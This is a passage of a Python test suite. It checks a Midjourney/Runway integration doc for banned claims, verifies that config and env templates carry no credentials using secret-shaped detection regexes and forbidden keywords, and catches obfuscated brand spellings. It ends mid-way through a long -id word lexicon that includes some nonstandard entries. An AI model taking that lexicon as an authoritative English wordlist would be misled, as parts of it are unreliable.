    r"(可以用|可|能)用脚本[^。.;；]{0,16}(midjourney|mj|生成)",
    r"automation(is)?allowed",
    r"automated(midjourney|mj)?(is)?allowed",
    r"(第三方|非官方|unofficial|代理)[^。.;；]{0,20}(接口|api|服务|中转|relay|proxy|可用|推荐|使用|接入|调用)",
    r"(接口|api|服务)[^。.;；]{0,12}(第三方|非官方|unofficial|代理)",
    r"上限(可|可以)?(放宽|提高|调到|设为|改到)",
    r"放宽到\d+次",
    r"(失败)?重试不收费",
    r"共享(一个|同一)?(key|密钥|账号)",
    r"共用(key|密钥|账号)",
    r"(octopus|平台|我们)可?代付",
    r"(产物)?url永久(有效)?",
    r"永久有效",
    r"(可|能|也)?(用于|用在|适用)saas",
    r"saas[^。.;；]{0,8}(可用|可以使用|能用|适用)",
)

def _assert_doc_pin(doc):
    """Whole-doc structural pin (conservative identity).

    Non-empty stripped lines, with verbatim duplicates of a legal
    line collapsed to their first occurrence, must equal
    EXPECTED_DOC_LINES exactly. Any appended / reworded / deleted
    / reordered line fails regardless of wording or tokens.
    """
    seen = []
    for line in doc.splitlines():
        stripped = line.strip()
        if stripped and stripped not in seen:
            seen.append(stripped)
    assert seen == list(EXPECTED_DOC_LINES), (
        "doc lines differ from verbatim pin; new/changed lines "
        "must update EXPECTED_DOC_LINES in the same reviewed PR: "
        f"extra={[l for l in seen if l not in EXPECTED_DOC_LINES]!r} "
        f"missing={[l for l in EXPECTED_DOC_LINES if l not in seen]!r}"
    )


def _flat(text):
    return re.sub(r"\s+", "", text).lower()


def _assert_no_false_claims(raw_doc):
    # Whole-doc pin on raw identity first (an exotic spelling of
    # a legal line is a new line and fails), then scans on the
    # normalised view.
    _assert_doc_pin(raw_doc)
    doc = _normalize(raw_doc)
    _assert_boundary_lines(doc)
    # Then the blacklist over the flattened doc with only the
    # verbatim legal lines scrubbed out (replaced by a sentence
    # break so scrubbing cannot glue two halves into a match).
    # No negation-window exemption: a "不要误解:" / "禁止误传,"
    # prefix in front of a blessing does not neutralise it, and
    # a reworded warning is not exempt either -- only the exact
    # legal lines are.
    flat = _flat(doc)
    for line in ALLOWED_BOUNDARY_LINES | set(EXACT_DOC_LINES):
        flat = flat.replace(_flat(line), "。")
    for pattern in FALSE_CLAIM_PATTERNS:
        match = re.search(pattern, flat)
        assert not match, (
            f"false/negated claim {pattern!r} matched "
            f"{match.group(0)!r}"
        )


def _strict_json(raw):
    """Parse JSON rejecting duplicate keys and NaN/Infinity constants.

    Python's default parser is last-wins on duplicate keys and accepts
    NaN/Infinity, which strict MCP clients reject or read differently;
    the template must not rely on either leniency.
    """

    def no_duplicates(pairs):
        obj = {}
        for key, value in pairs:
            if key in obj:
                raise ValueError(f"duplicate JSON key: {key}")
            obj[key] = value
        return obj

    def no_constants(name):
        raise ValueError(f"non-strict JSON constant: {name}")

    return json.loads(
        raw, object_pairs_hook=no_duplicates, parse_constant=no_constants
    )


def test_runway_mcp_template_is_official_hosted_oauth_no_key():
    raw = MCP_TEMPLATE.read_text(encoding="utf-8")
    # No huge-whitespace padding hiding content in the template.
    assert len(raw.encode("utf-8")) <= 1024
    assert raw.count("\n") <= 20
    assert all(len(line) <= 200 for line in raw.splitlines())
    data = _strict_json(raw)
    # Exact key sets at every level: no second server, no autoApprove
    # or other extra keys, no _comment for strict clients to trip on.
    assert set(data) == {"mcpServers"}
    assert set(data["mcpServers"]) == {"runway"}
    server = data["mcpServers"]["runway"]
    assert set(server) == {"type", "url"}
    # Claude Code .mcp.json remote entries need type http; url-only
    # is treated as stdio and skipped.
    assert server == {"type": "http", "url": OFFICIAL_MCP_URL}
    lowered = raw.lower()
    for forbidden in ("api_key", "secret", "token", "password", "bearer",
                      "headers", "command", "env", "autoapprove"):
        assert forbidden not in lowered


EXPECTED_ENV_TEMPLATE = (
    "# Runway Developer API (alternative to the hosted MCP template).\n"
    "# Each user creates their own developer account at dev.runwayml.com and\n"
    "# fills in their own key in the Hub secret vault or agent environment.\n"
    "# Never commit a real value, never share one key across users.\n"
    "# Requests go to https://api.dev.runwayml.com with an\n"
    "# X-Runway-Version: 2024-11-06 header (see docs/runway-midjourney-connect.md).\n"
    "RUNWAYML_API_SECRET=\n"
)


def test_runway_dev_env_template_has_empty_placeholder_only():
    raw = ENV_TEMPLATE.read_text(encoding="utf-8")
    # The whole file, comments included, is pinned verbatim: a key
    # cannot hide in a comment line, a second bare-value line, or a
    # colon/dash-shaped assignment.
    assert raw == EXPECTED_ENV_TEMPLATE
    lines = [
        line.strip()
        for line in raw.splitlines()
        if line.strip() and not line.strip().startswith("#")
    ]
    assert lines == ["RUNWAYML_API_SECRET="]
    # Belt and braces if the verbatim pin is ever relaxed: any
    # secret/token/key assignment shape (colon or equals), a
    # key-<value> shape, or a high-entropy bare token fails. The
    # empty RUNWAYML_API_SECRET= placeholder itself stays legal.
    key_shaped = re.compile(
        r"((secret|token|key|api[_-]?key)\s*[:=]\s*\S+"
        r"|\bkey[-:][^\s]{4,}"
        r"|key_[A-Za-z0-9]{8,}"
        r"|sk-[A-Za-z0-9]{8,}"
        r"|[Bb]earer\s+[A-Za-z0-9._-]{8,}"
        r"|\b[0-9a-fA-F]{32,}\b)",
        re.IGNORECASE,
    )
    bare_value = re.compile(r"\b(?=[A-Za-z0-9_-]*\d)(?=[A-Za-z0-9_-]*[A-Z])"
                            r"(?=[A-Za-z0-9_-]*[a-z])[A-Za-z0-9_-]{24,}\b")
    for line in raw.splitlines():
        if line.strip() == "RUNWAYML_API_SECRET=":
            continue
        assert not key_shaped.search(line), line
        assert not bare_value.search(line), line


def _guardrail_section(doc):
    start = doc.index("护栏 (credits")
    end = doc.index("未实测项", start)
    return doc[start:end]


_WILDCARD = "\ufffd"
_LEET = str.maketrans("013457", "oieast")
_CHAR_CLOSURE = {}


_HAN_RANGES = (
    (0x3400, 0x4DBF), (0x4E00, 0x9FFF), (0xF900, 0xFAFF),
    (0x20000, 0x2A6DF), (0x2A700, 0x2B73F), (0x2B740, 0x2B81F),
    (0x2B820, 0x2CEAF), (0x2F800, 0x2FA1F),
)


def _is_han(ch):
    return any(lo <= ord(ch) <= hi for lo, hi in _HAN_RANGES)


def _mj_compact(text):
    """One composed compact view: _normalize, then keep ASCII
    alphanumerics plus a wildcard placeholder for every other
    letter/mark/number character, driven by Unicode category
    (all L*, remaining M*, non-ASCII N*), never by a hand-kept
    script list. Unknown letters are never dropped, so
    "<unknown>idjourney" cannot collapse to a clean-looking
    "idjourney"; the placeholder matches any single target
    character within the wildcard budget in _mj_token_present.
    Han ideographs are the one exemption, by Han range (not by
    whole Lo category, which would also drop Hebrew/Arabic/
    Thai/Devanagari/Hangul/Kana letters), so ordinary Chinese
    template comments do not become wildcard runs. Also returns
    boundary flags aligned with the compact view (1 =
    punctuation, 2 = whitespace) plus each character's
    segment text: a long match spanning a whitespace
    boundary is a phrase, not a token (mid journey), and a
    short mj formed across a separator only blocks when the
    m side is a whole m-spelling segment (m.j, rn.j), so
    team json / return.json stay legal while punctuation
    splits of the token itself still block. Segment texts are
    the whole segment each character belongs to, with each
    character's offset inside it, so phrase anchoring can
    tell the exact word segments mid / journey from leet or
    fragment segments (m1 / dj0urn3y, mi / djourney)."""
    normalized = _normalize(text).replace(
        "runway-midjourney-connect", ""
    )
    out = []
    boundaries = []
    seg_ids = []
    seg_offsets = []
    segments = []
    pending = 0
    segment = None
    for ch in normalized.casefold():
        if ch.isspace():
            pending = 2
            segment = None
            continue
        if ch.isascii() and ch.isalnum():
            keep = ch
        elif _is_han(ch):
            continue
        elif unicodedata.category(ch)[0] in ("L", "M", "N"):
            keep = _WILDCARD
        else:
            pending = max(pending, 1)
            segment = None
            continue
        if segment is None:
            segment = []
            segments.append(segment)
        seg_offsets.append(len(segment))
        segment.append(keep)
        out.append(keep)
        boundaries.append(pending if len(out) > 1 else 0)
        seg_ids.append(len(segments) - 1)
        pending = 0
    compact = "".join(out)
    seg_texts = ["".join(segments[i]) for i in seg_ids]
    # The one legal mention, in compact form, with its boundary
    # flags removed in step.
    legal = "runwaymidjourneyconnect"
    start = compact.find(legal)
    if start >= 0:
        compact = compact[:start] + compact[start + len(legal):]
        boundaries = (
            boundaries[:start] + boundaries[start + len(legal):]
        )
        seg_texts = (
            seg_texts[:start] + seg_texts[start + len(legal):]
        )
        seg_offsets = (
            seg_offsets[:start] + seg_offsets[start + len(legal):]
        )
    return normalized, compact, boundaries, seg_texts, seg_offsets


def _char_closure(ch):
    """Closure of one character under leet fold and rot13, in
    any order and any number of times. Composition is per
    character, so mixed forms (plain m + rot13 j, leet i +
    rot13 d) match the same as uniform forms."""
    if ch not in _CHAR_CLOSURE:
        seen = {ch}
        frontier = [ch]
        while frontier:
            cur = frontier.pop()
            nxts = [cur.translate(_LEET)]
            if cur.isascii() and cur.isalpha():
                nxts.append(codecs.decode(cur, "rot13"))
            for nxt in nxts:
                if nxt not in seen:
                    seen.add(nxt)
                    frontier.append(nxt)
        _CHAR_CLOSURE[ch] = seen
    return _CHAR_CLOSURE[ch]


def _char_matches(ch, target):
    return ch == _WILDCARD or target in _char_closure(ch)


# Wildcard budget (B4-5): the short target mj never matches
# through a wildcard (both characters ASCII-anchored, confusable
# folds counting as exact), so a Russian/Greek/Hebrew word whose
# folded form is m<unknown>... is not an mj hit. Long targets
# allow at most this many wildcard positions, i.e. at least six
# exact ASCII anchors, so an unknown-script legal word cannot
# reach midjourney/idjourney while one-to-three substituted
# letters (B4-4) still block.
_MAX_WILDCARDS = 3


def _match_at(compact, i, target, j, wild=0, boundaries=None,
              strict=False, started=False, crossed=False,
              transformed=False):
    """Per-character mixed-transform match. A whitespace
    boundary inside the match is crossed, not fatal: the
    separator join composes with leet / rot13 / wildcard /
    rn folds (B4-3-R2), so m1<LF>dj0urn3y and zvq wbhearl
    block. The one exemption is the plain exact phrase: a
    match that crosses whitespace with every character exact
    and untransformed is the word phrase mid journey, which
    _contains_pattern anchors segment-exactly; here it simply
    does not count as a transformed token."""
    if wild > _MAX_WILDCARDS:
        return False
    if j == len(target):
        return strict or transformed or not crossed
    if i >= len(compact):
        return False
    if started and boundaries and boundaries[i] == 2:
        crossed = True
    # "m" may be spelled as the visual pair rn, or ea after
    # rot13 (rn+rot13 / rn+leet+rot13 compositions); each half
    # may itself be a homoglyph wildcard.
    if target[j] == "m" and i + 1 < len(compact):
        for a, b in (("r", "n"), ("e", "a")):
            pair_wild = (
                (compact[i] == _WILDCARD)
                + (compact[i + 1] == _WILDCARD)
            )
            pair_crossed = crossed or bool(
                boundaries and boundaries[i + 1] == 2
            )
            if (
                _char_matches(compact[i], a)
                and _char_matches(compact[i + 1], b)
                and _match_at(
                    compact, i + 2, target, j + 1,
                    wild + pair_wild, boundaries, strict, True,
                    pair_crossed, True,
                )
            ):
                return True
    return _char_matches(compact[i], target[j]) and _match_at(
        compact, i + 1, target, j + 1,
        wild + (compact[i] == _WILDCARD), boundaries, strict, True,
        crossed, transformed or compact[i] != target[j],
    )


# Ordinary-word cover predicate (B4-5-R2-R1-R1/R2,
# B4-5-R2-R1-R1-R1/R2, B4-5-R2-R1-R2-R1,
# B4-5-R2-R1-R2-R1-R1/R2): cover is decided once, in
# the normalisation layer, on the whole original
# segment under one coherent fold -- never on a prefix
# heuristic and never by word shape alone. Shape cannot
# separate an ordinary -id word (fetid, candid,
# pellucid) from a free word or prefix glued to id
# (testid, helloid, userid), nor from an ordinary word
# with junk attached (validxid, acidacidid): both
# satisfy every shape rule, and a shape predicate
# traded a wordlist with gaps for an unbounded junk
# hole (456 junk-stem escapes). The discriminator is
# lexicon-backed, in one place:
# - the whole segment is a dictionary -id/-aid/-oid
#   word (_ID_LEXICON, the full English -id family,
#   not the words a reviewer happened to name): a
#   whole-word lexicon hit is cover, full stop
#   (camelid, monoid, productid, systemoid are
#   genuine words, however their stems read);
# - or a productive -oid/-aid coinage whose stem is
#   not a dictionary free word, prefix or combining
#   form, judged against a dictionary-level word
#   table (_DICTIONARY, tens of thousands of common
#   English words, not a hand-kept stem subset:
#   adminoid, loginoid, accountoid, companyoid,
#   testoid, microoid, photoaid never qualify, and
#   neither do inflected stems admins/working,
#   derivational stems testity/adminous (suffix
#   stripping is morphological, one place: ity/ous/
#   ness/ment/ism/ist/ful/less/able/ible/ive/ship/
#   hood/dom/al/ic and kin, iterated), combining
#   roots chron/cosm/cyt/dendr/derm/dys/gastr/
#   hepat/immun/lith/neur/phon/phot/pyr/rhin/scop
#   (dictionary-level combining-form table, bare
#   and -o forms), lexical-gap tech stems
#   kubernetes/terraform/ansible, bare prefixes
#   unoid/reoid/antioid, or target-derived stems
#   mjoid/journeyoid/midqoid/qmidoid, however the
#   fold reads -- leet 4dminoid, rot13 grfgvq);
# - attachment, on the productive path too, by one
#   structural segmentation predicate (no threshold
#   enumeration): a stem segmentable into a lexical
#   chunk (a recognisable free word, not an obscure
#   dictionary abbreviation: test/admin/hello/cat,
#   never qua/vel/tes/sel/lor) plus junk of any
#   length or position -- junk-shaped remainder
#   (testabcd, qjkadmin, helloqjk, catq, dogj,
#   sunqq), junk inserted inside the chunk
#   (teqst, adqmin), a stacked productive suffix
#   (testoidoid, blorpoidaid), an exact lexical
#   partition with pieces >= 2 (gotest, testtest),
#   or a nonce piece glued to a lexical chunk
#   (blorptest, adminblorp) -- is not itself an
#   ordinary word. A coinage stem with no such
#   segmentation stays legal however exotic its
#   letters read (quazoid, velxoid, xaroid, zorboid,
#   blorxoid: x/z are coinage letters, not a blanket
#   edge ban; quintaroid/tesselloid: a root plus a
#   short syllabic suffix remainder ar/ell, or a
#   short syllabic onset before the chunk, is one
#   coinage stem, not a chunk plus junk).
# -mid and -valid endings stay closed families through
# the lexicon (amid/timid/humid/pyramid, valid/
# invalid are in it; themid, xvalid are not). A
# digit-leading segment (3id, 0id, 4id, fullwidth
# forms after NFKC) is never an ordinary word and
# never earns cover, however its leet fold reads
# (3 -> e laundering 3id into eid); an internal leet
# digit inside an ordinary word (v4lid, hybr1d) still
# earns cover under the coherent fold, as pinned.
_ID_LEXICON = frozenset((
    "abbasid abovesaid abraid abreid acalephoid acanthoid acarid acaroid "
    "acetamid acetanilid acetotoluid acetphenetid acetylid achaemenid "
    "achilleid acichlorid acid acidoid acipenserid acipenseroid acrid acridid "
    "acrocoracoid acromiocoracoid acromiodeltoid acromiohyoid acrostichoid "
    "actinocrinid actinoid adalid adamantoid adapid adenocancroid adenoid "
    "adenotyphoid adipoid adrenocorticosteroid adultoid aegeriid aeluroid "
    "aeneid aeolid aethalioid aforesaid afraid africanoid agamid agamoid "
    "agapetid agaricoid agaroid agatoid agglutinoid agialid agrionid "
    "agromyzid aid ailuroid albumenoid albuminoid albumoid alcaid alcid "
    "alcyonoid alectorioid alethopteroid alexandreid aleyrodid algid algoid "
    "aliethmoid aliquid alismoid alisphenoid alkaid alkaloid alkoxid "
    "allantoid allophanamid allophytoid allopolyploid allozooid almoravid "
    "aloid alopecoid alpid altaid amaranthoid amaroid amaryllid amberoid "
    "amboceptoid ambroid amebid ameboid americanoid amianthoid amid amidid "
    "amidofluorid amidoplastid aminoid ammocoetid ammocoetoid ammodytoid "
    "ammonitoid ammonoid amoebid amoeboid amphid amphidiploid amphiploid "
    "amphisbaenid amphisbaenoid amphistomoid amygdaloid amyloid amyloplastid "
    "anabantid anacid anammonid anangioid anaphylactoid anapsid anaspid "
    "anchitherioid ancistroid anconoid ancyroid andrenid android aneroid "
    "aneuploid anginoid angioid angloid anguid anguilloid anilid aniliid "
    "ankyroid annelid anneloid annuloid anomorhomboid anoplotherioid "
    "anoplotheroid antacid antacrid antennariid antherid antheroid "
    "antherozoid antherozooid anthoid anthomyiid anthozooid anthracoid "
    "anthribid anthropoid antiacid antialbumid antilipoid antimonid "
    "antiputrid antiskid antitabloid antithyroid antityphoid antlid apaid "
    "apartheid aperulosid apetaloid aphid aphidid aphthoid apinoid apioid "
    "apogonid apoplectoid aporrhaoid apsid apteroid aquarid aquilid arachnid "
    "arachnoid aradid aramid araneid arboroid archdruid arctiid arctoid "
    "ardeid arenoid argasid argentamid argid argilloid argolid argonautid "
    "arid arietid arilloid arisaid armenoid aroid arrhenoid arsacid "
    "arthrotyphoid aryballoid arytenoid asaphid asbestoid ascarid ascidioid "
    "ascidiozooid asclepidoid asconoid asilid asplenioid assyroid asterioid "
    "asteroid asthmatoid astraeid astragaloscaphoid astrid astroid athamantid "
    "athetoid athyrid athyroid atlantid atlantomastoid atlantoodontoid "
    "atloaxoid atloid atloidoaxoid atmid atrypoid attalid atticomastoid attid "
    "aulostomid auriculoid aurigid australioid australoid autacoid autocoid "
    "autohexaploid autopolyploid autotetraploid autotriploid autozooid avid "
    "avoid axoid ayyubid baccharoid backslid bacterid bacterioid bacteroid "
    "bactritoid baculoid bahmanid balaenid balaenoid balanid balanoid "
    "balistid bandaid bantoid barid barmaid basaltoid basihyoid basipterygoid "
    "basisphenoid basoid bassarid batoid batrachoid bdellid bdelloid bedrid "
    "beforesaid beid belemnid belemnoid beloid belonid belonoid benzenoid "
    "benzoid bepaid berberid berycid berycoid berylloid bestrid bethylid "
    "betweenmaid biacid bibionid bicuspid bid bielid bifid bifluorid "
    "biglenoid bimastoid bioflavinoid bioflavonoid bipinnatifid bipyramid "
    "bisphenoid bisulfid bitripinnatifid bituminoid blarnid blastid blastoid "
    "blastozooid blattid blattoid blechnoid blenniid blennioid blennoid "
    "bodonid boid boigid bombycid bondmaid bootid bopyrid borid boskopoid "
    "bostrychid bostrychoid botryoid botryopterid bovid bovoid brachioganoid "
    "brachypinacoid brachypyramid brachysclereid braconid bradypodoid braid "
    "branchiostomid brevicipitid brid bridemaid bridesmaid brighid brigid "
    "broid bromid bromocyanid bromoiodid bronchotyphoid brotulid bruchid "
    "bubastid buccinoid bufonid bulimoid bungaloid buprestid butanolid "
    "byssoid cablelaid cactoid caid calamarioid calamaroid calamitoid calanid "
    "calcaneoastragaloid calcaneocuboid calcaneoscaphoid calid callid "
    "calliphorid calotermitid calycoid camelid cameloid camelopardid camphoid "
    "campodeid campodeoid cancrid cancroid candid canid cannabinoid canopid "
    "capparid capricornid caprid capsid carabid carabidoid caraboid carangid "
    "carangoid carbanilid carchariid carcharioid carcinoid carcinomatoid "
    "cardioid carid caridoid caroid carotenoid carotid carotinoid carpid "
    "cartilaginoid caryatid cassidid cassiduloid cassinoid cassiopeid "
    "cataleptoid catenoid catocalid catostomid catostomoid cattyphoid catydid "
    "caucasoid ccid cebid ceboid cecidomyiid celloid celluloid centaurid "
    "centetid centrarchid centrarchoid centriscid centriscoid centroid "
    "cephalodiscid cephaloid cepheid cephid cerambycid ceratiid ceratioid "
    "ceratitoid ceratocricoid ceratohyoid ceratoid ceratopsid cercopid "
    "cercopithecid cercopithecoid cerebroid cerianthid cerianthoid cerithioid "
    "ceroid cervid cervoid cestoid cetid cetorhinid cetorhinoid chaetodontid "
    "chalcid chalcidid chalcidoid chalicotheriid chalicotherioid chambermaid "
    "chancroid characid characinid characinoid charadrioid charquid chasid "
    "chaudfroid cheloid chelonid cheloniid chelydroid chiasmodontid chid "
    "chimaerid chimaeroid chironomid chitinoid chlorid chloritoid chloroid "
    "chlorophylloid chloroplastid choanoid choleroid choloid "
    "chondroalbuminoid chondrocoracoid chondroid chondromucoid chondroxiphoid "
    "chordoid choreoid chorioallantoid chorioid choroid chromatid chromatoid "
    "chromid chromolipoid chromoplastid chroococcoid chrysalid chrysaloid "
    "chrysid chrysidid chrysomelid chrysopid chyloid chytrid cicadid cichlid "
    "cichloid cicindelid ciconiid ciconioid cid cidarid cimicid cimicoid "
    "cirsoid cissoid cixiid cladodontid cladonioid clathroid clavodeltoid "
    "cleidohyoid cleidomastoid cleoid clerid clinid clinoid clinopinacoid "
    "clinopyramid cloriodid clubionid clupeid clupeoid clypeastroid coaid "
    "coccid coccinellid coccoid coccolithophorid coccosteid cochlidiid "
    "coelacanthid coelacanthoid coenobioid coleopteroid colloid coloquintid "
    "colotyphoid colubrid colubroid columbid columboid comatulid cometoid "
    "comid comoid complementoid conchoid condyloid confervoid congrid "
    "congroid conicoid conidioid conoid conopid contoid cookmaid coracohyoid "
    "coracoid coracoprocoracoid coralloid coregonid coregonoid coreid cormoid "
    "coronoid corticoid corticosteroid corvoid corynid coryphaenid "
    "coryphaenoid corystoid cosinusoid cosmoid cossid costocoracoid "
    "costoxiphoid cotingid cotingoid cottid cottoid cotyledonoid cotyloid "
    "counterbid countermaid counterraid coverlid covid cowroid crambid "
    "cranioid craterid creamlaid crescentoid cresoxid cretinoid cricetid "
    "cricoarytenoid cricoid cricothyreoid cricothyroid criminaloid crinid "
    "crinoid crocodiloid crotalid crotaloid cryptorchid crystalloid ctenizid "
    "ctenoid cuboid cuckoomaid cucujid cuculoid culicid cuneocuboid "
    "cuneoscaphoid cupid cuproid curculionid cuspid cyamelid cyamid cyamoid "
    "cyanamid cyanid cyanoplastid cyathoid cyathophylloid cyathozooid "
    "cycadeoid cyclindroid cycloganoid cycloid cyclopoid cyclopteroid "
    "cydippid cygnid cylindrelloid cylindroid cymbid cymoid cynaroid cynipid "
    "cynipoid cynoid cynopithecoid cypraeid cypraeoid cyprid cypridinoid "
    "cyprinid cyprinodontoid cyprinoid cypselid cypseloid cysticercoid cystid "
    "cystoid cytoid dactyloid dactylozooid daedaloid dairymaid danaid daphnid "
    "daphnioid daphnoid dartoid dasypodoid dasyurid dasyuroid datiscosid "
    "david decafid decemfid decrepid deirid delphacid delphinid delphinoid "
    "deltoid demantoid demoid dendroid dentinoid dentoid depsid dermatoid "
    "dermestid dermestoid dermoid derrid desmid desmoid determinoid "
    "deuteroconid deuterozooid developoid devoid diacid diallagoid diamantoid "
    "dianilid diapsid diatomaceoid diazid dibromid dicranoid dictynid "
    "dictyoid dicyanid dicyemid did didelphid didelphoid didepsid didymoid "
    "dihalid dihybrid diiodid dikelocephalid dilucid dinichthyid dinoceratid "
    "dinornithid dinornithoid dioxid dipeptid diphosphid diphtheroid "
    "diphyozooid diphyzooid diplococcoid diploid dipnoid dipodid dipyramid "
    "disaccharid discinoid discoglossid discoglossoid discoid discomedusoid "
    "discriminoid disdodecahedroid diselenid dishexecontahedroid disilicid "
    "dispersoid disphenoid distemperoid disulfid disulfoxid disulphid "
    "disulphoxid ditremid divid djasakid dodecafid domoid doormaid dorippid "
    "draconid drassid drepanid drepanoid droid dromioid druid drumlinoid "
    "drumloid dryinid dryopithecid dryopteroid dulcid duodecimfid dynastid "
    "dytiscid eburneoid echeneid echeneidid echeneidoid echinid echinoid "
    "echiurid echiuroid ecoid ectethmoid ectocondyloid ectoethmoid "
    "ectopterygoid ectosphenoid eczematoid edaphosaurid edrioasteroid egrid "
    "eid elapid elapoid elaterid elateroid elementaloid elementoid eleotrid "
    "elephantoid ellipsoid elliptoid elucid elytroid emarcid emballonurid "
    "embiid embiotocid embiotocoid embraid embryoid emeroid emulsoid enalid "
    "encephaloid enchodontid enchodontoid enchytraeid encrinoid encyrtid "
    "endocarpoid endopolyploid endothelioid endotheloid endotoxoid eneid "
    "energid engrid enid entericoid enteroid entocarotid entocondyloid "
    "entoconid entomoid entopterygoid entosphenoid eodiscid epacrid epeirid "
    "ephemerid ephydrid epicarid epicoracoid epicycloid epidermatoid "
    "epidermoid epileptoid epiprecoracoid epipterygoid epithelioid epitheloid "
    "epitoxoid epitrochoid epuloid equid equoid ergatoid erichthoid erichtoid "
    "ericoid eridanid eriophyid erotylid eryopid eryopsid erysipelatoid "
    "erysipeloid erythroid erythroplastid escharoid eskimoid ethenoid "
    "etheostomoid ethid ethmoid ethmosphenoid ethylenoid eucleid euclid "
    "eucosmid euglenoid eulophid eumenid eunicid eunuchoid euomphalid "
    "eupatrid euphausid euphausiid euploid euplotid eurylaimoid eurypterid "
    "eurypteroid eurytomid eutectoid euthyroid evanid evernioid evolutoid "
    "extratorrid eyelid fabrikoid falconnoid falconoid fantaseid fascioloid "
    "fatimid fatuoid favelloid favositoid fecaloid feldspathoid felid feloid "
    "fenestellid fervid fetid fgrid fibrinoid fibroid fibromatoid ficoid fid "
    "fierasferid fierasferoid filamentoid filariid filicoid firstaid "
    "fistularioid flaccid flavid flavonoid florid fluid fluoborid fluorid "
    "fluoroid flustroid focaloid foetid forbid fordid foredid forelaid "
    "foresaid formicarioid formicaroid formicid fornaxid fracid fraid frigid "
    "fringillid fringilloid frontoethmoid fucoid fulgid fulgorid fulvid "
    "fumaroid fumid fungid fungoid furanoid furfuramid furfuroid furoid "
    "furunculoid fusoid gabbroid gadid gadoid gadslid gainsaid galactoid "
    "galeid galenoid galeoid gamasid gametoid gammarid gammaroid ganglioid "
    "ganoid gasterosteid gasterosteoid gasterozooid gastroid gastrozooid "
    "gavialoid geckoid geckotid geckotoid gekkonid gekkonoid gelatinoid "
    "gelechiid gelid geminid gemmoid gempylid genetoid geniohyoid geoid "
    "geometrid geometroid geomyid geophilid geosid gerrhosaurid geryonid "
    "getid ghassanid ghaznevid gid gigadoid ginglymoid ginglymostomoid "
    "giraffoid glenoid globoid globuloid glochid gloeocapsoid glossoid "
    "glottid glucid glucocorticoid glucolipid glucosid glusid glutoid glycid "
    "glycolipid glycoproteid glycuronid glyptodontoid gnaphalioid gneissoid "
    "gobiesocid gobiid gobioid goniatitid goniatitoid gonid gonidioid "
    "gonococcoid gonozooid gordiid gordioid gorilloid gracilariid granitoid "
    "granuloid graphitoid grapsoid gravid gregaloid grid groupoid gryllid "
    "guid guserid gymnotid gynaecoid gynandroid gynecoid gyrinid hadentomoid "
    "haematid haematoid haemoid haemorrhoid haemosporid haemuloid hagrid "
    "halichondroid halid haliotoid haliplid halleflintoid halogenoid haloid "
    "hamdmaid hamitoid hammaid handlaid handmaid haploid haplomid harrid "
    "hasid hearingaid helcoid helenioid helicoid helioid helminthoid "
    "helminthosporoid helodermatoid hematid hematoid hemerobiid hemipteroid "
    "hemipyramid hemiquinonoid hemispheroid hemoid hemophilioid hemorrhoid "
    "hemosporid heparinoid hepatoid hepialid heptagrid heptaploid heracleid "
    "heraclid herbid herculid hermokopid hernioid heroid herpetoid hesperid "
    "hesperiid hesperornithid hesperornithoid heterakid heterodontoid "
    "heteronereid heteroploid hexabromid hexacid hexacosihedroid "
    "hexactinellid hexadecahedroid hexagrammoid hexapetaloid hexaploid hid "
    "hinoid hippoboscid hippoid hippopotamoid hippurid hippuritoid hirudinoid "
    "hispid histioid histoid holectypoid holocentrid holocentroid "
    "holochoanoid holoptychiid holoquinoid holoquinonoid holothurioid "
    "homaloid homaroid homeoid homerid hominid hominoid homoeoid homonid "
    "hormonoid horrid housemaid humanoid humid hyaenid hyaenodontoid hyaloid "
    "hyalomucoid hybrid hydatid hydatoid hydnoid hydrachnid hydracid "
    "hydrencephaloid hydrid hydrobromid hydrocephaloid hydrochlorid "
    "hydrocolloid hydrofluorid hydroid hydromedusoid hydrometrid hydrophid "
    "hydrophilid hydrophiloid hydrophoid hydroxybutyricacid hyenoid hyloid "
    "hymenoid hymenomycetoid hyoid hyolithid hyolithoid hyothyreoid "
    "hyothyroid hyperacid hyperboloid hypercoracoid hyperdiploid "
    "hypereutectoid hyperploid hyperpyramid hypersolid hyperthyroid "
    "hypertorrid hypnoid hypnotoid hypoacid hypoconid hypoconulid "
    "hypocoracoid hypocycloid hypodiploid hypoeutectoid hypoid hypoploid "
    "hypothyroid hypotrochoid hypsiloid hypsilophodontid hypsilophodontoid "
    "hyracid hyracodontid hyracodontoid hyracoid hysterioid hysteroid "
    "hystricid hystricoid ibid ichneumonid ichneumonoid ichthyoid ichthyopsid "
    "ichthyornithoid ichthyosaurid ichthyosauroid icosteid icteroid idrisid "
    "iguanid iguanodontoid iguanoid illiquid ilysioid imid impallid impavid "
    "imputrid inachid inachoid indigoid individ indoloid indusioid infallid "
    "infracotyloid infraglenoid infrahyoid infusorioid inlaid insectoid "
    "insipid insolid insordid interarytenoid intercarotid intercondyloid "
    "intercoracoid interlaid intermastoid interpetaloid interpterygoid "
    "intersesamoid intrahyoid intramastoid intrathyroid intrepid inuloid "
    "invalid inviscid invivid iodid iodochlorid ipid iproniazid irid isarioid "
    "isatid isidioid isidoid isoamid isocyanid isoniazid isoprenoid isozooid "
    "isthmoid istiophorid isuroid ithomiid itonidid ixodid jamshid japygid "
    "japygoid jasperoid jaspoid jassid jassoid jelloid jerid jerrid julid "
    "juloid kaid karyatid katydid kefiatoid keid keloid keratinoid "
    "keratocricoid keratoid ketimid ketonimid ketosteroid kid kidvid "
    "kitchenmaid labelloid labrid labroid labrosaurid labrosauroid "
    "labyrinthodontid labyrinthodontoid lacertid lacertiloid lacertoid "
    "lacmoid lactid lactoid lactoproteid lactosid laid lambdoid lamelloid "
    "lamiid laminarioid lamnid lamnoid lampyrid landslid languid lanioid "
    "lanthanid larid lariid laroid laryngotyphoid lasiocampid laundrymaid "
    "leatheroid lecaniid lecanoroid lecidioid lecithoid lecythid lecythoid "
    "leishmanioid lemurid lemuroid lentoid leodicid leonid lepadid lepadoid "
    "lepid lepidodendrid lepidodendroid lepidoid lepidopterid lepidosirenoid "
    "lepidosteoid lepismoid leporid leprid leproid leptid leptocephalid "
    "leptocephaloid lernaeoid leucitoid leucocytoid leucoid leuconoid "
    "leucoplastid leukemid leukemoid leukoctyoid leukocytoid lianoid "
    "libellulid libelluloid librid lichenoid lid liguloid limacinid limacoid "
    "limnophilid limnorioid limoid limpid limulid limuloid linguatuloid "
    "lingulid linguloid linyphiid liparid liparoid lipid lipidoid lipoid "
    "liquid lithobiid lithobioid lithodid lithoid lithosiid litorinoid "
    "lituitoid lituoloid livid locustid loessoid lophiid lophiodontoid "
    "loricarioid loricoid lucanid lucid luciferoid lucinoid lumbricid "
    "lumbricoid lunoid lupid lupoid lurid lutianid lutianoid lycaenid lycid "
